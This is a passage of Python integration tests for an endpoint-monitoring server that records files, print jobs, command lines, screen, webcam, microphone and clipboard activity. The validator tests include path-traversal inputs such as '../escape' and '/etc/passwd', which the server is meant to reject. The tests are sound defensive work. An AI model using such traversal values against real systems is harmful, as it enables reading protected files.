    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[file_event["id"]]["context"]["shadowId"] == shadow_id and
           stored[file_event["id"]]["actionLabel"] == "Создан файл" and
           stored[file_event["id"]]["initiatorProcessId"] == 4242 and
           stored[file_event["id"]]["initiatorApplication"] == "explorer.exe" and
           stored[file_event["id"]]["initiatorSource"] == "etw" and
           stored[file_event["id"]]["initiatorAccount"] == sid and
           stored[file_event["id"]]["initiatorSession"] == "2" and
           stored[rename["id"]]["context"]["previousPath"] == r"Reports\example.txt" and
           stored[rename["id"]]["initiatorProcessId"] is None and
           stored[usb_mount["id"]]["context"]["mountPoint"] == "E:\\" and
           stored[print_event["id"]]["actionLabel"] == "Сохранена теневая копия задания печати" and
           stored[print_event["id"]]["initiatorSource"] == "print-owner",
           "new Windows sources are displayed with canonical metadata and initiator attribution")

    def upload(shadow, event_id, category, filename, media, *, data=content, expected=204):
        query = urllib.parse.urlencode({"eventId": event_id, "category": category, "filename": filename,
                                        "mediaType": media, "truncated": "false"})
        return call("POST", f"/device/shadow-copies/{shadow}?{query}", key=key, status=expected,
                    headers={"Content-Type": "application/octet-stream"}, raw=data)

    upload(shadow_id, file_event["id"], "file", "example.txt", "text/plain")
    upload(shadow_id, file_event["id"], "file", "example.txt", "text/plain")
    upload(shadow_id, file_event["id"], "file", "example.txt", "text/plain", data=b"other", expected=409)
    upload(shadow_id, file_event["id"], "file", "other.txt", "text/plain", expected=409)
    upload(shadow_id, file_event["id"], "print", "example.txt", "text/plain", expected=409)
    upload(shadow_id, str(uuid.uuid4()), "file", "example.txt", "text/plain", expected=404)
    upload(str(uuid.uuid4()), file_event["id"], "file", "example.txt", "text/plain",
           data=b"x" * 2049, expected=413)
    upload(str(uuid.uuid4()), file_event["id"], "file", "example.txt", "text/plain", data=b"", expected=400)
    upload(print_shadow, print_event["id"], "print", "00042.SPL", "application/octet-stream", data=print_content)
    expect(call("GET", f"/shadow-copies/{shadow_id}", actor="analyst", binary=True) == content,
           "file shadow copy is stored encrypted and returned intact")
    expect(call("GET", f"/shadow-copies/{print_shadow}", actor="owner", binary=True) == print_content,
           "print shadow copy is returned intact to an investigator")
    call("GET", f"/shadow-copies/{shadow_id}", actor="admin", status=403)
    call("GET", f"/shadow-copies/{shadow_id}", status=401)
    call("GET", f"/shadow-copies/{uuid.uuid4()}", actor="analyst", status=404)
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.19.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "sourceStatus": {"file-ops": "ready", "print-spool": "ready", "usb-device": "ready", "etw": "ready"}})
    now = dt.datetime.now(dt.timezone.utc)
    window = {"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}
    coverage = {row["source"]: row for row in call("GET", params("/events/coverage/" + device["deviceId"], **window),
                                                    actor="analyst")["sources"]}
    expect(coverage["file-ops"]["count"] == 2 and coverage["file-ops"]["status"] == "ready" and
           coverage["print-spool"]["count"] == 1 and coverage["print-spool"]["status"] == "ready" and
           coverage["usb-device"]["count"] == 1 and coverage["usb-device"]["status"] == "ready" and
           coverage["etw"]["status"] == "ready",
           "new Windows channels have coverage counts and agent diagnostics")



def verify_command_line(call, item):
    group = "command-line-fixture"
    base = dict(enabled=True, categories=["process"], applications=["*"], group=group, contact="",
                description="Synthetic process command line")
    call("POST", "/policies", actor="owner", status=400,
         data=dict(base, categories=["application"], commandLineCaptureEnabled=True))
    policy = call("POST", "/policies", actor="owner", data=dict(base, commandLineCaptureEnabled=True))
    expect(policy["commandLineCaptureEnabled"] is True, "process command line policy saved")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "command-line-test",
                  "os": "Windows test", "version": "0.25.0"})
    key = device["deviceToken"]
    delivered = call("GET", "/device/policy", key=key)
    expect(delivered["commandLineCaptureEnabled"] is True, "agent receives process command line policy")
    valid = dict(item, id=str(uuid.uuid4()), category="process", source="windows-security",
                 account="S-1-5-21-1-2-3-1000", session="0x1f", action="process-started", result="observed",
                 context={"eventId": "4688", "recordId": "77", "application": "powershell.exe",
                          "processId": "4661", "parentProcessId": "123",
                          "commandLine": "powershell.exe -NoProfile -Command Get-Process"})
    wrong_action = dict(valid, id=str(uuid.uuid4()), action="process-exited",
                        context=dict(valid["context"], eventId="4689"))
    replied = call("POST", "/device/events", key=key, data={"events": [valid, wrong_action]})
    expect(replied == {"accepted": 1, "discarded": 1, "duplicates": 0},
           f"process command line event contract: {replied}")
    stored = next(row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")
                  if row["id"] == valid["id"])
    expect(stored["context"]["commandLine"] == valid["context"]["commandLine"] and
           stored["actionLabel"].startswith("Запущено приложение ") and "powershell.exe" in stored["actionLabel"],
           "process command line is stored and displayed")
    other_group = "command-line-disabled"
    call("POST", "/policies", actor="owner",
         data=dict(base, group=other_group, commandLineCaptureEnabled=False))
    other_token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": other_group})["token"]
    other = call("POST", "/enroll", data={"token": other_token, "hostname": "command-line-disabled",
                 "os": "Windows test", "version": "0.25.0"})
    rejected = call("POST", "/device/events", key=other["deviceToken"], data={"events": [valid]})
    expect(rejected == {"accepted": 0, "discarded": 1, "duplicates": 0},
           "command line event is rejected when policy disables capture")
    too_long = dict(valid, id=str(uuid.uuid4()), context=dict(valid["context"], commandLine="x" * 1500))
    ignored = call("POST", "/device/events", key=key, data={"events": [too_long]})
    expect(ignored == {"accepted": 1, "discarded": 0, "duplicates": 0} and
           not any(row["id"] == too_long["id"] and "commandLine" in row["context"]
                   for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")),
           "oversized command line is dropped from stored context")
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.25.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "sourceStatus": {"windows-security": "ready"}})


def verify_event_shards(call, item):
    group = "event-shard-fixture"
    policy = call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["application"],
        applications=["*"], group=group, contact="", description="Synthetic event shards"))
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "event-shards-test",
                  "os": "Windows test", "version": "0.27.0"})
    old_event = dict(item, id=str(uuid.uuid4()), occurredAt="2025-01-15T12:00:00Z")
    accepted = call("POST", "/device/events", key=device["deviceToken"], data={"events": [old_event]})
    expect(accepted == {"accepted": 1, "discarded": 0, "duplicates": 0},
           f"historical event accepted for shard fixture: {accepted}")
    call("POST", "/event-shards", actor="analyst", status=403, data={"month": "2025-01"})
    call("POST", "/event-shards", actor="admin", status=400, data={"month": "2025-13"})
    call("POST", "/event-shards", actor="admin", status=400, data={"month": "202501"})
    listed = call("GET", "/event-shards", actor="admin")
    january = next(row for row in listed["months"] if row["month"] == "2025-01")
    expect(january["rawRows"] >= 1 and january["rawBytes"] > 0 and january["shard"] is None,
           "event shard list reports raw month volume before build")
    built = call("POST", "/event-shards", actor="admin", data={"month": "2025-01"})
    expect(built["table"] == "event_shard_202501" and built["rows"] >= 1 and built["sizeBytes"] > 0 and
           built["rawRows"] >= 1, "monthly aggregate shard table is built with metadata")
    call("POST", "/event-shards", actor="admin", status=409, data={"month": "2025-01"})
    listed = call("GET", "/event-shards", actor="admin")
    january = next(row for row in listed["months"] if row["month"] == "2025-01")
    expect(january["shard"]["table"] == "event_shard_202501" and january["shard"]["rows"] >= 1,
           "built shard is listed with rows and size")
    call("GET", "/event-shards", actor="analyst", status=403)
    call("DELETE", "/event-shards/2025-02", actor="admin", status=404)
    call("DELETE", "/event-shards/2025-01", actor="admin", status=204)
    listed = call("GET", "/event-shards", actor="admin")
    january = next(row for row in listed["months"] if row["month"] == "2025-01")
    expect(january["shard"] is None and january["rawRows"] >= 1,
           "deleting shard drops aggregate table but preserves raw events")
    rows = call("GET", params("/events", deviceId=device["deviceId"], **{"from": "2025-01-01T00:00:00Z",
                                                                        "to": "2025-02-01T00:00:00Z"}),
                actor="analyst")
    expect(any(row["id"] == old_event["id"] for row in rows),
           "raw event remains searchable after aggregate shard deletion")
    audit = call("GET", "/audit?action=build_event_shard&limit=5", actor="owner")
    expect(any("2025-01" in row["target"] for row in audit), "shard build is audited")

def verify_recordings(call, item):
    group = "recording-fixture"
    base = dict(enabled=True, categories=["video", "camera", "microphone"], applications=["*"],
                description="Synthetic recordings", group=group, contact="")
    for name, value in (("videoDurationSeconds", 2), ("videoIntervalSeconds", 5),
                        ("videoFrameIntervalMs", 100), ("videoJpegQuality", 39),
                        ("videoMaxSide", 4000), ("videoMaxBytes", 1024), ("videoTarget", "monitor"),
                        ("cameraDurationSeconds", 61), ("cameraIntervalSeconds", 4000),
                        ("cameraFrameIntervalMs", 6000), ("cameraJpegQuality", 90),
                        ("cameraMaxSide", 799), ("cameraMaxBytes", 8388609),
                        ("microphoneDurationSeconds", 2), ("microphoneIntervalSeconds", 29),
                        ("microphoneSampleRate", 7999), ("microphoneMaxBytes", 65535)):
        call("POST", "/policies", actor="owner", status=400, data=dict(base, **{name: value}))
    policy = call("POST", "/policies", actor="owner", data=dict(base, videoTarget="window",
        videoDurationSeconds=5, videoIntervalSeconds=120, videoFrameIntervalMs=250, videoJpegQuality=60,
        videoMaxSide=1024, videoMaxBytes=2097152, cameraDurationSeconds=4, cameraIntervalSeconds=90,
        cameraFrameIntervalMs=300, cameraJpegQuality=50, cameraMaxSide=960, cameraMaxBytes=1048576,
        microphoneDurationSeconds=6, microphoneIntervalSeconds=60, microphoneSampleRate=22050,
        microphoneMaxBytes=1048576))
    expect(policy["videoTarget"] == "window" and policy["videoDurationSeconds"] == 5 and
           policy["videoMaxBytes"] == 2097152 and policy["cameraJpegQuality"] == 50 and
           policy["microphoneSampleRate"] == 22050 and policy["microphoneMaxBytes"] == 1048576,
           "recording policy fields saved")
    presets = call("GET", "/rules/presets", actor="owner")
    expect({row["key"] for row in presets} >= {"video-recorded", "camera-recorded", "microphone-recorded"} and
           all(row["category"] in ("video", "camera", "microphone")
               for row in presets if row["key"] in ("video-recorded", "camera-recorded", "microphone-recorded")),
           "recording rule presets available")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "recording-test",
                  "os": "Windows test", "version": "0.22.0"})
    key = device["deviceToken"]
    sid = "S-1-5-21-1-2-3-4010"

    def video_package():
        frames = [bytes([0xFF, 0xD8, 1, 2, 0xFF, 0xD9]), bytes([0xFF, 0xD8, 3, 4, 0xFF, 0xD9])]
        header = json.dumps({"width": 640, "height": 480, "durationMs": 1000, "frameCount": len(frames)},
                            separators=(",", ":")).encode()
        body = b"DLP1" + bytes([1, 1]) + struct.pack("<H", len(header)) + header
        body += b"".join(struct.pack("<II", index * 500, len(frame)) + frame for index, frame in enumerate(frames))
        return body

    video_data = video_package()
    wav_data = b"RIFF" + struct.pack("<I", 36 + 3200) + b"WAVEfmt " + struct.pack("<IHHIIHH", 16, 1, 1, 8000, 16000, 2, 16) \
               + b"data" + struct.pack("<I", 3200) + bytes([0x10, 0x20] * 1600)
    video_id, camera_id, audio_id = str(uuid.uuid4()), str(uuid.uuid4()), str(uuid.uuid4())
    video_fields = {"recordingId": video_id, "sha256": hashlib.sha256(video_data).hexdigest(),
                    "fileName": "video-test.dlpmedia", "fileSize": str(len(video_data)),
                    "mediaType": "application/vnd.dlpsimple.media", "format": "dlpmedia", "durationMs": "1000",
                    "width": "640", "height": "480", "frames": "2", "target": "window", "application": "explorer.exe"}
    camera_fields = dict(video_fields, recordingId=camera_id, fileName="camera-test.dlpmedia",
                         fileSize=str(len(video_data)), sha256=hashlib.sha256(video_data).hexdigest())
    camera_fields.pop("target")
    audio_fields = {"recordingId": audio_id, "sha256": hashlib.sha256(wav_data).hexdigest(),
                    "fileName": "microphone-test.wav", "fileSize": str(len(wav_data)),
                    "mediaType": "audio/wav", "format": "wav", "durationMs": "1000"}
    video_event = dict(item, id=str(uuid.uuid4()), category="video", source="windows-video", account=sid,
                       session="3", action="video-recorded", result="observed", context=video_fields)
    camera_event = dict(item, id=str(uuid.uuid4()), category="camera", source="windows-camera", account=sid,
                        session="3", action="camera-recorded", result="observed", context=camera_fields)
    audio_event = dict(item, id=str(uuid.uuid4()), category="microphone", source="windows-microphone", account=sid,
                       session="3", action="microphone-recorded", result="observed", context=audio_fields)
    invalid = [
        dict(video_event, id=str(uuid.uuid4()), category="camera"),
        dict(video_event, id=str(uuid.uuid4()), source="windows-camera"),
        dict(video_event, id=str(uuid.uuid4()), action="file-created"),
        dict(video_event, id=str(uuid.uuid4()), account="not-a-sid"),
        dict(video_event, id=str(uuid.uuid4()), context={k: v for k, v in video_fields.items() if k != "recordingId"}),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, recordingId="bad")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, sha256="z" * 64)),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, fileName="../escape.dlpmedia")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, fileName="video-test.wav")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, fileSize=str(2097152 + 1))),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, durationMs="6001")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, width="0")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, target="all")),
        dict(video_event, id=str(uuid.uuid4()), context=dict(video_fields, application="C:/bad.exe")),
        dict(camera_event, id=str(uuid.uuid4()), context={k: v for k, v in camera_fields.items() if k != "frames"}),
        dict(audio_event, id=str(uuid.uuid4()), context=dict(audio_fields, format="dlpmedia")),
        dict(audio_event, id=str(uuid.uuid4()), context=dict(audio_fields, mediaType="application/vnd.dlpsimple.media")),
        dict(audio_event, id=str(uuid.uuid4()), context=dict(audio_fields, durationMs="7001")),
        dict(audio_event, id=str(uuid.uuid4()), context=dict(audio_fields, fileName="microphone-test.dlpmedia")),
    ]
    response = call("POST", "/device/events", key=key,
                    data={"events": [video_event, camera_event, audio_event] + invalid})
    expect(response == {"accepted": 3, "discarded": len(invalid), "duplicates": 0},
           f"recording event contract: {response}")
    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[video_event["id"]]["actionLabel"] == "Запись видео рабочего стола" and
           stored[video_event["id"]]["context"]["recordingId"] == video_id and
           stored[video_event["id"]]["context"]["target"] == "window" and
           stored[video_event["id"]]["account"] == sid and stored[video_event["id"]]["session"] == "3" and
           stored[camera_event["id"]]["actionLabel"] == "Запись веб-камеры" and
           stored[audio_event["id"]]["actionLabel"] == "Запись микрофона",
           "recording events preserve metadata and labels")

    def upload(recording, event_id, payload, content_type="application/vnd.dlpsimple.media", expected=204):
        return call("POST", f"/device/recordings/{recording}?eventId={event_id}", key=key, status=expected,
                    headers={"Content-Type": content_type}, raw=payload)

    call("POST", f"/device/recordings/{video_id}", key=key, status=400, raw=video_data)
    upload(video_id, str(uuid.uuid4()), video_data, expected=404)
    upload(video_id, video_event["id"], video_data[:-1], expected=409)
    upload(video_id, video_event["id"], b"not-a-container", expected=409)
    upload(camera_id, video_event["id"], video_data, expected=409)
    upload(video_id, video_event["id"], video_data)
    upload(video_id, video_event["id"], video_data)
    upload(video_id, video_event["id"], b"other-bytes", expected=409)
    upload(camera_id, camera_event["id"], video_data)
    upload(audio_id, audio_event["id"], wav_data, content_type="audio/wav")
    upload(str(uuid.uuid4()), video_event["id"], video_data, expected=409)
    expect(call("GET", f"/recordings/{video_id}", actor="analyst", binary=True) == video_data,
           "video recording is stored encrypted and returned intact")
    expect(call("GET", f"/recordings/{camera_id}", actor="owner", binary=True) == video_data,
           "camera recording is returned intact")
    expect(call("GET", f"/recordings/{audio_id}", actor="analyst", binary=True) == wav_data,
           "microphone recording is returned intact")
    call("GET", f"/recordings/{video_id}", actor="admin", status=403)
    call("GET", f"/recordings/{video_id}", status=401)
    call("GET", f"/recordings/{uuid.uuid4()}", actor="analyst", status=404)
    videos = call("GET", params(f"/fleet/devices/{device['deviceId']}/recordings", category="video"), actor="admin")
    expect(videos["total"] == 1 and videos["items"][0]["id"] == video_id and
           videos["items"][0]["durationMs"] == 1000 and videos["items"][0]["width"] == 640 and
           videos["items"][0]["frames"] == 2 and videos["items"][0]["session"] == "3" and
           videos["items"][0]["inCase"] is False, "recording list exposes verified metadata")
    all_recordings = call("GET", f"/fleet/devices/{device['deviceId']}/recordings?page=1&size=50", actor="admin")
    expect(all_recordings["total"] == 3 and all_recordings["inCases"] == 0 and
           all_recordings["retentionDays"] == 7, "recording totals and retention")
    details = call("GET", "/fleet/devices/" + device["deviceId"], actor="admin")
    expect(details["recordingCount"] == 3 and details["recordingBytes"] == len(video_data) * 2 + len(wav_data) and
           details["caseRecordingCount"] == 0, "device details include recording counters")
    fleet_item = call("GET", "/fleet/devices?q=recording-test", actor="admin")["items"][0]
    expect(fleet_item["recordingCount"] == 3 and fleet_item["recordingBytes"] == len(video_data) * 2 + len(wav_data),
           "fleet listing includes recording counters")
    call("DELETE", f"/fleet/devices/{device['deviceId']}/recordings/{video_id}", actor="analyst", status=403)
    removed = call("DELETE", f"/fleet/devices/{device['deviceId']}/recordings/{video_id}", actor="admin", status=200)
    expect(removed["deleted"] == 1 and removed["bytes"] == len(video_data), "recording deletion reports bytes")
    call("GET", f"/recordings/{video_id}", actor="analyst", status=404)
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.22.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "sourceStatus": {"video": "ready", "camera": "ready", "microphone": "ready"}})
    now = dt.datetime.now(dt.timezone.utc)
    window = {"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}
    coverage = {row["source"]: row for row in call("GET", params("/events/coverage/" + device["deviceId"], **window),
                                                    actor="analyst")["sources"]}
    expect(coverage["video"]["count"] == 0 and coverage["video"]["status"] == "ready" and
           coverage["camera"]["count"] == 1 and coverage["camera"]["status"] == "ready" and
           coverage["microphone"]["count"] == 1 and coverage["microphone"]["status"] == "ready",
           "recording channels appear in coverage with heartbeat status")
    call("DELETE", f"/fleet/devices/{device['deviceId']}/recordings/{camera_id}", actor="admin", status=200)
    call("DELETE", f"/fleet/devices/{device['deviceId']}/recordings/{audio_id}", actor="admin", status=200)



def verify_clipboard_media(call, item):
    group = "clipboard-media-fixture"
    base = dict(enabled=True, categories=["clipboard"], applications=["*"], group=group, contact="",
                description="Synthetic clipboard files and images")
    for field in ("clipboardFilesEnabled", "clipboardImagesEnabled"):
        call("POST", "/policies", actor="owner", status=400,
             data=dict(base, categories=["session"], **{field: True}))
    policy = call("POST", "/policies", actor="owner",
                  data=dict(base, clipboardFilesEnabled=True, clipboardImagesEnabled=True))
    expect(policy["clipboardFilesEnabled"] is True and policy["clipboardImagesEnabled"] is True,
           "clipboard files and image policy flags saved")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "clipboard-media-test",
                  "os": "Windows test", "version": "0.26.0"})
    key = device["deviceToken"]
    delivered = call("GET", "/device/policy", key=key)
    expect(delivered["clipboardFilesEnabled"] is True and delivered["clipboardImagesEnabled"] is True,
           "agent receives clipboard files and image flags")
    sid = "S-1-5-21-1-2-3-1000"
    files = dict(item, id=str(uuid.uuid4()), category="clipboard", source="windows-clipboard",
                 account=sid, session="2", action="files-copied", result="observed",
                 context={"application": "explorer.exe", "clipboardFileCount": "2",
                          "clipboardFileNames": "Alpha.txt\nBeta.pdf"})
    image = dict(item, id=str(uuid.uuid4()), category="clipboard", source="windows-clipboard",
                 account=sid, session="2", action="image-copied", result="observed",
                 context={"application": "mspaint.exe", "clipboardImageSha256": "a" * 64,
                          "clipboardImageBytes": "12345", "clipboardImageWidth": "640",
                          "clipboardImageHeight": "480"})
    text = dict(item, id=str(uuid.uuid4()), category="clipboard", source="windows-clipboard",
                account=sid, session="2", action="text-copied", result="observed",
                context={"application": "notepad.exe", "clipboardText": "synthetic clipboard text"})
    invalid = [
        dict(files, id=str(uuid.uuid4()), context={"application": "explorer.exe", "clipboardFileCount": "0",
             "clipboardFileNames": "Alpha.txt"}),
        dict(files, id=str(uuid.uuid4()), context={"application": "explorer.exe", "clipboardFileCount": "1",
             "clipboardFileNames": "../escape.txt"}),
        dict(files, id=str(uuid.uuid4()), context={"application": "explorer.exe", "clipboardFileCount": "2",
             "clipboardFileNames": "Alpha.txt\nBeta.pdf", "clipboardText": "extra"}),
        dict(image, id=str(uuid.uuid4()), context=dict(image["context"], clipboardImageSha256="A" * 64)),
        dict(image, id=str(uuid.uuid4()), context=dict(image["context"], clipboardImageBytes="16777217")),
        dict(image, id=str(uuid.uuid4()), context=dict(image["context"], clipboardImageWidth="0")),
        dict(image, id=str(uuid.uuid4()), context=dict(image["context"], clipboardText="extra")),
    ]
    reply = call("POST", "/device/events", key=key, data={"events": [files, image, text] + invalid})
    expect(reply == {"accepted": 3, "discarded": len(invalid), "duplicates": 0},
           f"clipboard files and image contract: {reply}")
    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[files["id"]]["context"]["clipboardFileNames"] == "Alpha.txt\nBeta.pdf" and
           stored[files["id"]]["actionLabel"].startswith("Скопированы файлы") and
           stored[image["id"]]["context"]["clipboardImageSha256"] == "a" * 64 and
           stored[image["id"]]["actionLabel"].startswith("Скопировано изображение") and
           stored[text["id"]]["context"]["clipboardText"] == "synthetic clipboard text",
           "clipboard files and image metadata stored with labels")
    disabled_group = "clipboard-media-disabled"
    call("POST", "/policies", actor="owner", data=dict(base, group=disabled_group))
    disabled_token = call("POST", "/enrollment-tokens", actor="owner",
                          data={"minutes": 5, "group": disabled_group})["token"]
    disabled = call("POST", "/enroll", data={"token": disabled_token, "hostname": "clipboard-media-disabled",
                    "os": "Windows test", "version": "0.26.0"})
    rejected = call("POST", "/device/events", key=disabled["deviceToken"],
                    data={"events": [dict(files, id=str(uuid.uuid4())), dict(image, id=str(uuid.uuid4())),
                                     dict(text, id=str(uuid.uuid4()))]})
    expect(rejected == {"accepted": 1, "discarded": 2, "duplicates": 0},
           f"files and image metadata rejected when policy flags are off while text remains allowed: {rejected}")

def verify_unix_agent(call, item):
    group = "unix-agent-fixture"
    base = dict(enabled=True, categories=["file", "application", "process", "clipboard", "session"],
                applications=["*"], description="Synthetic Linux/macOS agent", group=group, contact="")
    for name, value in (
        ("unixPaths", ["bad"]), ("unixPaths", ["docs|relative/path"]), ("unixPaths", ["docs|/tmp/../etc"]),
        ("unixPaths", ["Bad_id|/tmp/dlp"]), ("unixPaths", ["docs|/tmp/" + "a" * 250]),
        ("unixLogPaths", ["relative.log"]), ("unixLogPaths", ["/var/log/../etc/passwd"]),
        ("unixLogPaths", ["/var/log/" + "a" * 240]),
        ("unixExcludedApplications", ["bad/app"]), ("unixExcludedApplications", ["*"]),
    ):
        call("POST", "/policies", actor="owner", status=400, data=dict(base, **{name: value}))
    policy = call("POST", "/policies", actor="owner", data=dict(base,
        unixPaths=["docs|/tmp/dlp-docs", "deep|/tmp/dlp-docs/sub"],
        unixLogPaths=["/var/log/dlp-app.log"], unixExcludedApplications=["keepass"]))
    expect(policy["unixPaths"] == ["docs|/tmp/dlp-docs", "deep|/tmp/dlp-docs/sub"] and
           policy["unixLogPaths"] == ["/var/log/dlp-app.log"] and
           policy["unixExcludedApplications"] == ["keepass"],
           "Linux/macOS policy fields are validated and saved")
    call("POST", "/enroll", status=400, data={"token": "a" * 64, "hostname": "x", "os": "x", "version": "0.24.0",
                                               "platform": "android"})
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "linux-test",
                  "os": "Linux test", "version": "0.24.0", "platform": "linux"})
    key = device["deviceToken"]
    delivered = call("GET", "/device/policy", key=key)
    expect(delivered["version"] == policy["version"] and delivered["unixPaths"] == policy["unixPaths"] and
           delivered["unixLogPaths"] == policy["unixLogPaths"],
           "Unix agent receives policy with unix paths and log paths")
    details = call("GET", "/fleet/devices/" + device["deviceId"], actor="admin")
    expect(details["sourceKind"] == "linux" and details["hostname"] == "linux-test",
           "Linux device is visible in fleet details")
    fleet = call("GET", "/fleet/devices?q=linux-test", actor="admin")
    expect(fleet["total"] == 1 and fleet["items"][0]["id"] == device["deviceId"],
           "Linux device appears in fleet workstation list")
    now = dt.datetime.now(dt.timezone.utc)
    base_event = dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), account="alice", session="7")
    file_event = dict(base_event, category="file", source="linux-preload", action="file-written",
                      result="observed", context={"scopeId": "docs", "relativePath": "reports/a.txt",
                      "application": "bash", "policyVersion": str(policy["version"]), "fileSize": "12"})
    rename_event = dict(base_event, id=str(uuid.uuid4()), category="file", source="linux-preload",
                        action="file-renamed", result="observed", context={"scopeId": "deep",
                        "relativePath": "sub/b.txt", "previousPath": "sub/a.txt", "application": "mv",
                        "policyVersion": str(policy["version"])})
    log_event = dict(base_event, id=str(uuid.uuid4()), category="file", source="linux-logfile",
                     action="log-changed", result="observed", context={"logPath": "/var/log/dlp-app.log",
                     "logLine": "synthetic log line", "application": "logfile"})
    window_event = dict(base_event, id=str(uuid.uuid4()), category="application", source="linux-window",
                        action="foreground-observed", result="observed",
                        context={"application": "xterm", "wmClass": "XTerm"})
    tty_event = dict(base_event, id=str(uuid.uuid4()), category="process", source="linux-tty",
                     action="command-observed", result="observed",
                     context={"application": "bash", "tty": "history", "commandText": "echo synthetic"})
    clipboard_event = dict(base_event, id=str(uuid.uuid4()), category="clipboard", source="linux-clipboard",
                           action="text-copied", result="observed",
                           context={"application": "xterm", "clipboardText": "copied text"})
    session_event = dict(base_event, id=str(uuid.uuid4()), category="session", source="linux-session",
                         action="session-started", result="observed", context={"application": "login"})
    invalid = [
        dict(file_event, id=str(uuid.uuid4()), source="windows-file-ops"),
        dict(file_event, id=str(uuid.uuid4()), source="macos-file"),
        dict(file_event, id=str(uuid.uuid4()), action="file-copied"),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], scopeId="other")),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], relativePath="../escape")),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], relativePath="/etc/passwd")),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], application="bad/app")),
        dict(rename_event, id=str(uuid.uuid4()), context=dict(rename_event["context"], previousPath="../x")),
        dict(log_event, id=str(uuid.uuid4()), context=dict(log_event["context"], logPath="/var/log/other.log")),
        dict(log_event, id=str(uuid.uuid4()), context=dict(log_event["context"], logLine="line\nnext")),
        dict(window_event, id=str(uuid.uuid4()), context={"application": "keepass", "wmClass": "KeePass"}),
        dict(window_event, id=str(uuid.uuid4()), context={"application": "xterm", "wmClass": "bad/class"}),
        dict(window_event, id=str(uuid.uuid4()), action="window-focused"),
        dict(tty_event, id=str(uuid.uuid4()), context={"application": "bash -x", "tty": "history"}),
        dict(tty_event, id=str(uuid.uuid4()), context={"application": "bash", "tty": "bad tty"}),
        dict(tty_event, id=str(uuid.uuid4()), context={"application": "bash"}),
        dict(clipboard_event, id=str(uuid.uuid4()), context={"application": "xterm", "clipboardText": "bad\x01text"}),
        dict(session_event, id=str(uuid.uuid4()), action="interactive-logon"),
        dict(base_event, id=str(uuid.uuid4()), account="", category="file", source="linux-file",
             action="file-created", result="observed", context={"scopeId": "docs", "relativePath": "a.txt"}),
    ]
    response = call("POST", "/device/events", key=key,
                    data={"events": [file_event, rename_event, log_event, window_event, tty_event,
                                     clipboard_event, session_event] + invalid})
    expect(response == {"accepted": 7, "discarded": len(invalid), "duplicates": 0},
           f"Unix agent event contract: {response}")
    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[file_event["id"]]["actionLabel"] == "Записан файл" and
           stored[file_event["id"]]["context"] == {"scopeId": "docs", "relativePath": "reports/a.txt",
                                                   "application": "bash", "policyVersion": str(policy["version"]),
                                                   "fileSize": "12"} and
           stored[rename_event["id"]]["actionLabel"] == "Переименован файл" and
           stored[log_event["id"]]["actionLabel"] == "Изменён лог-файл" and
           stored[log_event["id"]]["context"]["logLine"] == "synthetic log line" and
           stored[window_event["id"]]["actionLabel"] == "Активное окно: xterm" and
           stored[tty_event["id"]]["actionLabel"] == "Команда в терминале" and
           stored[tty_event["id"]]["context"]["commandText"] == "echo synthetic" and
           stored[clipboard_event["id"]]["context"]["clipboardText"] == "copied text" and
           stored[session_event["id"]]["actionLabel"] == "Начало сеанса",
           "Unix events preserve safe context and canonical labels")
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.24.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "activeAccount": "alice",
               "sourceStatus": {"linux-preload": "ready", "linux-file": "file-scope-missing",
                                "linux-logfile": "ready", "linux-window": "ready", "linux-tty": "ready",
                                "linux-clipboard": "ready", "linux-session": "ready"}})
    window = {"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}
    coverage = {row["source"]: row for row in call("GET", params("/events/coverage/" + device["deviceId"], **window),
                                                    actor="analyst")["sources"]}
    expect(coverage["linux-preload"]["count"] == 2 and coverage["linux-preload"]["status"] == "ready" and
